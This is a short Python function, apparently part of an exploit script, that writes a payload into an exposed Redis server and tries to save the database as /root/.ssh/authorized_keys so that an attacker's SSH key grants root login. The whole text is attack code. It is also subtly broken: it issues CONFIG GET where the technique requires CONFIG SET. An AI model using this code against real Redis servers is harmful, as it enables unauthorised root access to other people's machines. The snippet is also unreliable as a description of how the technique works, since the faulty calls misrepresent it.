def install(r, payload):
    r.cmd("SET", "sshkey", payload)
    print(r.cmd("CONFIG", "GET", "dir", "/root/.ssh/"))
    print(r.cmd("CONFIG", "GET", "dbfilename", "authorized_keys"))
    print("[*] Saving to disk...")
    print(r.cmd("SAVE"))

